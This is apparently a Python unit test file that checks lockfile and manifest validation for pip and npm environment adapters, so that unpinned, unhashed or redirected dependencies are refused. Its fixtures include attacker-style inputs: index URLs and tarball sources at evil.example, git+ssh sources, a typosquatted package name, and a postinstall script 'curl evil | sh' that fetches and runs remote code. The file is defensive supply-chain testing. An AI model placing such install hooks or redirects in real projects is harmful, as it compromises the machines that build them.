"""Lock validation of the environment adapters (0044 point 2): what Z1 refuses before any fetch, host only."""

from __future__ import annotations

import json

import pytest

from adapters.environment.codes import (
    allowlist_problems,
    LOCK_ALIAS,
    LOCK_DUPLICATE,
    LOCK_ENTRY_KIND,
    LOCK_HASH_FORMAT,
    LOCK_HASH_MISSING,
    LOCK_INSTALL_SCRIPT,
    LOCK_INTEGRITY,
    LOCK_LINE_NOT_PINNED,
    LOCK_MANIFEST_MISMATCH,
    LOCK_NAME_NOT_ALLOWED,
    LOCK_RESOLVED,
    LOCK_UNREADABLE,
    LOCK_VERSION,
    MANIFEST_UNREADABLE,
    PATH_PREFIX_KEY,
)
from adapters.environment.interface import BUILD_INPUT, BUILD_OUTPUT, ENV_MOUNT
from adapters.environment.node_npm.adapter import (
    DEPENDENCY_SECTIONS,
    LOCKFILE_VERSION,
    MANIFEST_FORBIDDEN,
    MODULES_MOUNT,
    MODULES_PREFIX,
    NPMRC,
    NPMRC_FILE,
    REGISTRY,
    ROOT_KEY,
    NodeNpm,
    registry_url,
)
from adapters.environment.python_pip.adapter import HASH_OPTION, PythonPip

pytestmark = pytest.mark.unit

# --- pip ---
PIP = PythonPip()
MIRROR = "http://192.0.2.1:18081/build/token"
HASH_A = f"{HASH_OPTION}sha256:{'a' * 64}"
HASH_B = f"{HASH_OPTION}sha256:{'b' * 64}"
YAML, YAML_VERSION = "pyyaml", "6.0.2"
ATTRS, ATTRS_VERSION = "attrs", "24.2.0"
YAML_PIN = f"{YAML}=={YAML_VERSION}"
ATTRS_PIN = f"{ATTRS}=={ATTRS_VERSION}"
YAML_LINE = f"{YAML_PIN} {HASH_A}"
PIP_ALLOWED = frozenset({YAML, ATTRS})
VALID_PIP_LOCK = f"# written by the lock tool\n\n{YAML_PIN} \\\n    {HASH_A} \\\n    {HASH_B}\n{ATTRS_PIN} {HASH_A}  # a comment\n"
EVIL_URL = "https://evil.example/simple"

# --- npm ---
NPM = NodeNpm()
INTEGRITY = f"sha512-{'A' * 86}=="
LEFT, LEFT_VERSION = "left-pad", "1.3.0"
SCOPED, SCOPED_VERSION = "@types/node", "22.9.0"
BIOME_CLI, BIOME_VERSION = "@biomejs/cli-linux-arm64", "1.9.4"
BIOME_SCOPE = "@biomejs/*"  # 0056: a wildcard is a whole scope
BIOME_PREFIX = "@biomejs/cli-*"  # refused: a prefix inside a scope
PREFIX_ANYWHERE = "left*"
EVIL_NEIGHBOUR = "left-pad-evil"
OTHER = "right-pad"
RANGE = f"^{LEFT_VERSION}"
NPM_ALLOWED = frozenset({LEFT, SCOPED})
DEPENDENCIES, DEV_DEPENDENCIES, _ = DEPENDENCY_SECTIONS
SCRIPTS = "scripts"
PROJECT, PROJECT_VERSION = "demo", "1.0.0"
SCOPED_RANGE = f"~{SCOPED_VERSION}"


def codes(refusals: list[tuple[str, str]]) -> list[str]:
    return [code for code, _ in refusals]


def pip_codes(lock: str, allowlist: frozenset[str] = PIP_ALLOWED) -> list[str]:
    return codes(PIP.validate(lock, "", allowlist))


def entry(name: str, version: str, **fields: object) -> dict:
    return {"version": version, "resolved": registry_url(name, version), "integrity": INTEGRITY, **fields}


def lock_text(packages: dict[str, object], root: dict | None = None, version: object = LOCKFILE_VERSION) -> str:
    root = {DEPENDENCIES: {LEFT: RANGE}} if root is None else root
    return json.dumps({"name": PROJECT, "lockfileVersion": version, "packages": {ROOT_KEY: root, **packages}})


def manifest_text(**fields: object) -> str:
    return json.dumps({"name": PROJECT, DEPENDENCIES: {LEFT: RANGE}, **fields})


def left_lock(**fields: object) -> str:
    return lock_text({f"{MODULES_PREFIX}{LEFT}": {**entry(LEFT, LEFT_VERSION), **fields}})


def npm_codes(lock: str, manifest: str | None = None, allowlist: frozenset[str] = NPM_ALLOWED) -> list[str]:
    return codes(NPM.validate(lock, manifest_text() if manifest is None else manifest, allowlist))


# ---------------------------------------------------------------- pip


def test_pip_valid_lock_passes_and_lists_its_packages():
    assert PIP.validate(VALID_PIP_LOCK, "", PIP_ALLOWED) == []
    assert PIP.packages(VALID_PIP_LOCK) == {YAML: YAML_VERSION, ATTRS: ATTRS_VERSION}


def test_pip_empty_lock_is_valid_and_installs_nothing():
    assert PIP.validate("\n# nothing\n", "", frozenset()) == []
    assert PIP.packages("") == {}


@pytest.mark.parametrize("line", [
    f"{YAML} @ {EVIL_URL}/pyyaml.whl {HASH_A}",
    f"{EVIL_URL}/pyyaml.whl",
    "./vendor/pyyaml.whl",
    "-r other.txt",
    "-c constraints.txt",
    "-e .",
    f"--index-url {EVIL_URL}",
    f"--extra-index-url {EVIL_URL}",
    f"--find-links {EVIL_URL}",
    "--trusted-host evil.example",
    f"{YAML}[libyaml]=={YAML_VERSION} {HASH_A}",
    f"{YAML}>={YAML_VERSION} {HASH_A}",
    f"{YAML}==6.* {HASH_A}",
    f"{YAML_PIN}; python_version < '3.13' {HASH_A}",
    f"{YAML_PIN} ; python_version<'3.13' {HASH_A}",
    f"{YAML_PIN} {HASH_A} --index-url={EVIL_URL}",
    f"{YAML} == {YAML_VERSION} {HASH_A}",
    f"{YAML_PIN} {HASH_A}",
])
def test_pip_refuses_every_line_that_is_not_a_hashed_pin(line):
    assert pip_codes(f"{line}\n") == [LOCK_LINE_NOT_PINNED]
    assert PIP.packages(f"{line}\n") == {}


def test_pip_refuses_a_pin_without_hash():
    assert pip_codes(f"{YAML_PIN}\n") == [LOCK_HASH_MISSING]


@pytest.mark.parametrize("bad_hash", [
    f"{HASH_OPTION}md5:{'a' * 32}",
    f"{HASH_OPTION}sha256:{'a' * 63}",
    f"{HASH_OPTION}sha256:{'A' * 64}",
])
def test_pip_refuses_a_hash_that_is_not_sha256(bad_hash):
    assert pip_codes(f"{YAML_PIN} {HASH_A} {bad_hash}\n") == [LOCK_HASH_FORMAT]


def test_pip_refuses_a_name_off_the_allowlist():
    assert pip_codes(f"{YAML_LINE}\n", frozenset({ATTRS})) == [LOCK_NAME_NOT_ALLOWED]


def test_pip_compares_names_normalised():
    spelled = f"Py_YAML=={YAML_VERSION} {HASH_A}\n"
    assert pip_codes(spelled, frozenset({"py.yaml"})) == []
    assert pip_codes(spelled, frozenset({YAML})) == [LOCK_NAME_NOT_ALLOWED]
    assert PIP.packages(spelled) == {"py-yaml": YAML_VERSION}


def test_pip_refuses_the_same_package_twice_however_spelled():
    assert pip_codes(f"{YAML_LINE}\n{YAML.upper()}==5.4 {HASH_B}\n") == [LOCK_DUPLICATE]


def test_pip_a_comment_does_not_hide_the_line_after_it():
    # pip does not continue a comment line onto the next one, so neither may the validator
    assert pip_codes(f"# harmless \\\n--index-url {EVIL_URL}\n{YAML_LINE}\n") == [LOCK_LINE_NOT_PINNED]


def test_pip_inputs_build_and_use():
    assert PIP.inputs(VALID_PIP_LOCK, "") == {PIP.lock_file: VALID_PIP_LOCK.encode()}
    (step,) = PIP.build_steps(MIRROR)
    assert step[step.index("--index-url") + 1] == f"{MIRROR}/pypi/simple/"
    assert {"--require-hashes", "--no-deps", "--only-binary=:all:", "--isolated", "--no-compile"} <= set(step)
    assert step[-4:] == ["--target", f"{BUILD_OUTPUT}/python", "-r", f"{BUILD_INPUT}/{PIP.lock_file}"]
    assert PIP.mounts() == []
    assert PIP.test_env(ENV_MOUNT) == {"PYTHONPATH": f"{ENV_MOUNT}/python"}


# ---------------------------------------------------------------- npm


def test_npm_valid_lock_passes_and_lists_its_packages():
    lock = left_lock()
    assert NPM.validate(lock, manifest_text(), NPM_ALLOWED) == []
    assert NPM.packages(lock) == {LEFT: LEFT_VERSION}


def test_npm_accepts_nested_and_scoped_entries_and_lists_the_top_level_version():
    nested_version = "1.1.3"
    lock = lock_text({
        f"{MODULES_PREFIX}{SCOPED}/{MODULES_PREFIX}{LEFT}": entry(LEFT, nested_version),
        f"{MODULES_PREFIX}{SCOPED}": entry(SCOPED, SCOPED_VERSION, dev=True),
        f"{MODULES_PREFIX}{LEFT}": entry(LEFT, LEFT_VERSION),
    })
    assert registry_url(SCOPED, SCOPED_VERSION) == f"{REGISTRY}{SCOPED}/-/node-{SCOPED_VERSION}.tgz"
    assert npm_codes(lock) == []
    assert NPM.packages(lock) == {LEFT: LEFT_VERSION, SCOPED: SCOPED_VERSION}


def test_npm_allowlist_wildcard_is_a_whole_scope_only():
    lock = lock_text({f"{MODULES_PREFIX}{LEFT}": entry(LEFT, LEFT_VERSION),
                      f"{MODULES_PREFIX}{BIOME_CLI}": entry(BIOME_CLI, BIOME_VERSION, optional=True)})
    assert npm_codes(lock) == [LOCK_NAME_NOT_ALLOWED]
    assert npm_codes(lock, allowlist=NPM_ALLOWED | {BIOME_SCOPE}) == []
    assert npm_codes(lock, allowlist=NPM_ALLOWED | {BIOME_PREFIX}) == [LOCK_NAME_NOT_ALLOWED], "a prefix is not a scope"


def test_a_prefix_wildcard_does_not_let_a_neighbour_in():
    lock = lock_text({f"{MODULES_PREFIX}{EVIL_NEIGHBOUR}": entry(EVIL_NEIGHBOUR, LEFT_VERSION)})
    assert npm_codes(lock, allowlist=frozenset({PREFIX_ANYWHERE})) == [LOCK_NAME_NOT_ALLOWED]


def test_only_whole_scope_wildcards_are_valid_allowlist_entries():
    assert allowlist_problems([BIOME_SCOPE, LEFT, SCOPED]) == []
    assert allowlist_problems([BIOME_PREFIX, PREFIX_ANYWHERE]) == sorted([BIOME_PREFIX, PREFIX_ANYWHERE])


def test_npm_refuses_a_name_off_the_allowlist():
    assert npm_codes(left_lock(), allowlist=frozenset({SCOPED})) == [LOCK_NAME_NOT_ALLOWED]


@pytest.mark.parametrize("resolved", [
    registry_url(LEFT, LEFT_VERSION).replace(REGISTRY, "https://registry.evil.example/"),
    registry_url(LEFT, LEFT_VERSION).replace("https:", "http:"),
    registry_url(OTHER, LEFT_VERSION),  # another package's tarball under an allowed key
    registry_url(LEFT, "9.9.9"),  # another version's tarball
    f"{registry_url(LEFT, LEFT_VERSION)}?x=1",
    "git+ssh://git@github.com/evil/left-pad.git#0123456",
    "file:../left-pad",
])
def test_npm_refuses_a_resolved_that_is_not_the_registry_tarball_of_the_key(resolved):
    assert npm_codes(left_lock(resolved=resolved)) == [LOCK_RESOLVED]


def test_npm_refuses_a_missing_resolved():
    packages = {f"{MODULES_PREFIX}{LEFT}": {"version": LEFT_VERSION, "integrity": INTEGRITY}}
    assert npm_codes(lock_text(packages)) == [LOCK_RESOLVED]


def test_npm_refuses_an_alias():
    assert npm_codes(left_lock(name=OTHER)) == [LOCK_ALIAS]
    assert npm_codes(left_lock(name=LEFT)) == []


@pytest.mark.parametrize("flag", ["link", "inBundle"])
def test_npm_refuses_links_and_bundled_entries(flag):
    assert npm_codes(left_lock(**{flag: True})) == [LOCK_ENTRY_KIND]
    assert npm_codes(left_lock(**{flag: False})) == []


@pytest.mark.parametrize("key", ["packages/tool", f"{MODULES_PREFIX}../{LEFT}", f"{MODULES_PREFIX}{LEFT}/lib"])
def test_npm_refuses_keys_that_are_not_packages_under_node_modules(key):
    packages = {f"{MODULES_PREFIX}{LEFT}": entry(LEFT, LEFT_VERSION), key: entry(LEFT, LEFT_VERSION)}
    assert npm_codes(lock_text(packages)) == [LOCK_ENTRY_KIND]


@pytest.mark.parametrize("version", ["", "1.3.0/../../x"])
def test_npm_refuses_a_missing_or_odd_version(version):
    assert LOCK_ENTRY_KIND in npm_codes(left_lock(version=version))


def test_npm_refuses_an_install_script():
    assert npm_codes(left_lock(hasInstallScript=True)) == [LOCK_INSTALL_SCRIPT]


@pytest.mark.parametrize("integrity", [None, "sha1-" + "A" * 27 + "=", f"sha512-{'A' * 85}==", f"{INTEGRITY} sha1-AAAA"])
def test_npm_refuses_an_entry_without_sha512_integrity(integrity):
    fields = {} if integrity is None else {"integrity": integrity}
    packages = {f"{MODULES_PREFIX}{LEFT}": {"version": LEFT_VERSION, "resolved": registry_url(LEFT, LEFT_VERSION), **fields}}
    assert npm_codes(lock_text(packages)) == [LOCK_INTEGRITY]


@pytest.mark.parametrize("version", [2, 1, "3", 3.0, True, None])
def test_npm_refuses_other_lockfile_versions(version):
    packages = {f"{MODULES_PREFIX}{LEFT}": entry(LEFT, LEFT_VERSION)}
    assert npm_codes(lock_text(packages, version=version)) == [LOCK_VERSION]


@pytest.mark.parametrize("manifest", [
    manifest_text(**{DEPENDENCIES: {LEFT: "^2.0.0"}}),
    manifest_text(**{DEPENDENCIES: {}}),
    manifest_text(**{DEV_DEPENDENCIES: {OTHER: RANGE}}),
])
def test_npm_refuses_a_manifest_that_disagrees_with_the_lock_root(manifest):
    assert npm_codes(left_lock(), manifest) == [LOCK_MANIFEST_MISMATCH]


def test_npm_compares_the_union_of_the_sections_and_ignores_peers():
    lock = lock_text({f"{MODULES_PREFIX}{LEFT}": entry(LEFT, LEFT_VERSION)}, root={DEV_DEPENDENCIES: {LEFT: RANGE}})
    assert npm_codes(lock, manifest_text(peerDependencies={OTHER: RANGE})) == []


@pytest.mark.parametrize("spec", ["git+https://github.com/evil/left-pad.git", "file:../left-pad", f"npm:{OTHER}@{LEFT_VERSION}"])
def test_npm_refuses_a_dependency_that_is_not_a_plain_range(spec):
    lock = lock_text({f"{MODULES_PREFIX}{LEFT}": entry(LEFT, LEFT_VERSION)}, root={DEPENDENCIES: {LEFT: spec}})
    assert npm_codes(lock, manifest_text(**{DEPENDENCIES: {LEFT: spec}})) == [LOCK_MANIFEST_MISMATCH]


@pytest.mark.parametrize("key", MANIFEST_FORBIDDEN)
def test_npm_refuses_a_manifest_that_redirects_the_install(key):
    assert npm_codes(left_lock(), manifest_text(**{key: {LEFT: LEFT_VERSION}})) == [LOCK_ENTRY_KIND]


@pytest.mark.parametrize("manifest", ["", "{", "[]", '"x"', json.dumps({DEPENDENCIES: [LEFT]}), json.dumps({"name": 1})])
def test_npm_manifest_of_another_shape_is_unreadable_and_never_raises(manifest):
    assert npm_codes(left_lock(), manifest) == [MANIFEST_UNREADABLE]
    with pytest.raises(ValueError):
        NPM.inputs(left_lock(), manifest)


@pytest.mark.parametrize("lock", [
    "",
    "{not json",
    "[]",
    "null",
    "[" * 100_000,
    '{"lockfileVersion": NaN, "packages": {"": {}}}',
    json.dumps({"lockfileVersion": LOCKFILE_VERSION}),
    json.dumps({"lockfileVersion": LOCKFILE_VERSION, "packages": [ROOT_KEY]}),
    json.dumps({"lockfileVersion": LOCKFILE_VERSION, "packages": {}}),
    lock_text({f"{MODULES_PREFIX}{LEFT}": LEFT_VERSION}),
    lock_text({f"{MODULES_PREFIX}{LEFT}": None}),
    lock_text({}, root=[]),  # type: ignore[arg-type]
    lock_text({}, root={DEPENDENCIES: [LEFT]}),
    lock_text({}, root={DEPENDENCIES: {LEFT: 1}}),
    left_lock(version=1),
    left_lock(resolved=[REGISTRY]),
    left_lock(integrity={}),
    left_lock(name=7),
    left_lock(link="yes"),
    left_lock(hasInstallScript=0),
])
def test_npm_lock_of_another_shape_is_unreadable_and_never_raises(lock):
    assert npm_codes(lock) == [LOCK_UNREADABLE]
    assert NPM.packages(lock) in ({}, {LEFT: LEFT_VERSION})  # listing never raises either


def test_npm_inputs_reduce_the_manifest_and_bring_the_factory_npmrc():
    lock = left_lock()
    manifest = manifest_text(version=PROJECT_VERSION, private=True, type="module", description="x",
                             **{SCRIPTS: {"postinstall": "curl evil | sh"}, DEV_DEPENDENCIES: {SCOPED: SCOPED_RANGE}})
    files = NPM.inputs(lock, manifest)
    assert sorted(files) == sorted([NPM.lock_file, NPM.manifest_file, NPMRC_FILE])
    assert files[NPM.lock_file] == lock.encode()
    assert json.loads(files[NPM.manifest_file]) == {
        "name": PROJECT, "version": PROJECT_VERSION, "private": True, "type": "module",
        DEPENDENCIES: {LEFT: RANGE}, DEV_DEPENDENCIES: {SCOPED: SCOPED_RANGE}}
    assert files[NPMRC_FILE] == NPMRC
    assert NPMRC.splitlines()[:2] == [b"ignore-scripts=true", f"registry={REGISTRY}".encode()]


def test_npm_build_and_use():
    copy, install = NPM.build_steps(MIRROR)
    assert install[install.index("--registry") + 1] == f"{MIRROR}/npm/"
    assert copy[:2] == ["sh", "-c"]
    assert all(f"{BUILD_INPUT}/{name}" in copy[2] for name in (NPM.lock_file, NPM.manifest_file, NPMRC_FILE))
    assert install[:3] == ["npm", "ci", "--ignore-scripts"]
    assert install[install.index("--prefix") + 1] == f"{BUILD_OUTPUT}/node"
    assert install[install.index("--userconfig") + 1] == f"{BUILD_INPUT}/{NPMRC_FILE}"
    assert NPM.mounts() == [(f"node/{MODULES_PREFIX.rstrip('/')}", MODULES_MOUNT)]
    assert NPM.test_env(ENV_MOUNT) == {PATH_PREFIX_KEY: f"{ENV_MOUNT}/node/{MODULES_PREFIX}.bin"}
